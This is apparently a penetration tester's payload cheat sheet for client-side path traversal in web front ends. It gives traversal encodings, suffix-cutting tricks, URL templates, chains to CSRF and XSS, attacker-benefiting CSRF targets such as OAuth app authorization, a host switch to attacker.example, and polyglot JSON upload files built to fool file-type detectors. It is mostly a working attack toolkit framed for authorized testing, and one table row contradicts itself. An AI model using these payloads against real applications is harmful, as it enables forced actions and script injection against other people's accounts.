# godmode-cspt arsenal

Strings and gadgets for [SKILL.md](SKILL.md). `gmcspt1` is a canary: grep Burp history for it. Always check the request the browser actually sent, and the path the server actually received.

> Authorized testing only. Use your own attacker and victim accounts and benign target endpoints.

## 1. Canary and confirmation

```text
gmcspt1                         value reaches the request path?
123%2fasdf%2f..                 no-op traversal: same request as baseline => ../ accepted (Eval Villain tip)
..%2Fgmcspt1                    router decodes %2F => GET /api/gmcspt1
..                              exactly '..' survives encodeURIComponent and still climbs one segment
```

## 2. Traversal encodings

| String in the page URL | What reaches the fetch path | Why |
|---|---|---|
| `..%2F` | `../` | router decodes the param once |
| `%2e%2e%2F` | `%2e%2e/` -> `..` after parsing | WHATWG URL parser treats `%2e%2e` as a double-dot segment |
| `.%2e%2F`, `%2e.%2F`, `%2E%2E%2F` | `..` after parsing | case-insensitive `%2e` matching |
| `..%5C` | `..\` -> `../` | `\` is a separator for http(s) |
| `..%252F` | `..%2F` -> `../` | router or app decodes twice |
| `..%252F` (React Router `matchPath`) | `../` | 2026 study: `matchPath` replaces uppercase `%2F` only; `%252f` does not traverse |
| `.%09.%2F` | `.<TAB>./` -> `../` | URL parser strips ASCII tab/CR/LF before parsing; filters that look for `..` miss it |
| `%2F%2Fattacker.example` | `//attacker.example` | only when your value is the first argument of `new URL(value, base)` or the whole URL |

Encode for the layer you target: the address bar decodes nothing in the path, the router usually decodes once, some apps call `decodeURIComponent` again.

## 3. Cutting the fixed suffix

```text
<target>%3F           -> ?  everything after becomes query string
<target>%23           -> #  fragment, never sent (works when the client concatenates before fetch)
<target>%3Fx%3D       -> ?x=  when the suffix must parse as a value
<target>%2F..%2F..    -> climb back over a known suffix depth (rarely needed)
```

## 4. Source-specific templates

```text
Path param:   https://app.example/notes/..%2F..%2Fapi%2Fv2%2Fgmcspt1
Query:        https://app.example/viewer?file=..%2F..%2Fgmcspt1
Fragment:     https://app.example/#/item/..%2Fgmcspt1
Stored:       set your profile/object field (e.g. "avatarId") to "../../gmcspt1", view it as the victim
JSON file:    upload {"_id":"../../gmcspt1?"} where the front end loads the file and reuses _id in a path
```

## 5. Sink inventory (Burp)

```text
Proxy > HTTP history: filter by host = api.app.example, group by method.
For each method list the endpoints the app calls; these are the reachable targets for a source with
that method. Prefer endpoints that ignore the body or accept the body your source's request carries.
CSPT Burp extension: right-click a sink -> "Send sinks(host/method) To Organizer".
```

## 6. CSPT2CSRF target ideas (choose benign ones for the PoC)

```text
POST   /api/users/me/notifications/test        harmless, proves a state-changing call
POST   /api/projects/<attacker-project>/join   joins victim to an attacker-controlled project
PUT    /api/users/me/preferences               body often ignored or partially merged
DELETE /api/sessions/<id>                      only on your own accounts
POST   /api/oauth/apps/<attacker-app>/authorize  high impact; demonstrate on your own victim account only
```

## 7. CSPT2XSS chain shapes

```text
GET source -> same-origin open redirect -> attacker JSON/HTML rendered by the page
GET source -> JSONP endpoint (callback param) -> script context, where the client loads it as a script
GET source -> endpoint returning a user-controlled field (bio, file content) -> innerHTML sink
GET source -> attacker-uploaded JSON object -> its "id" feeds a later POST (GET-to-POST chain)
```

## 8. Upload gadgets (Doyensec, 2025-01-09)

Goal: an uploaded file that passes the server's type check and is still valid JSON for the front end's `JSON.parse`, carrying a traversal in the field the client reuses.

```json
{"aaa":"WEBP","_id":"../../../../gmcspt1?"}
```
`file-type` reads `WEBP` at offset 8 (`{"aaa":"` is 8 bytes), so this is detected as an image.

```text
mmmagic:  put "%PDF" inside a JSON string within the first 1024 bytes:
          {"magic":"%PDF-1.4","_id":"../../../../gmcspt1?"}
pdflib:   needs a real PDF structure with at least one page; build PDF objects separated by spaces
          (not %0A line feeds) inside a JSON value so the file stays JSON. The xref need not be correct.
file:     a PDF-in-JSON file is classified as JSON first; pad with whitespace past file's default 1 MB
          read limit so JSON detection fails and it falls back to PDF.
```

Check the byte offsets with `xxd gadget.json | head -2` before uploading.

## 9. Code patterns to grep

```text
fetch(`/api/notes/${id}`)                      template literal with route param
axios.get('/api/users/' + params.userId)       concatenation
http.get(`${base}/files/${route.snapshot.paramMap.get('name')}`)   Angular
$fetch(`/api/items/${route.params.id}`)        Nuxt
fetch(`/api/${page.params.slug}`)              SvelteKit
url.replace('{id}', id)                        generated OpenAPI clients
new URL(userValue, location.origin)            host switch if userValue starts with // or a scheme
```
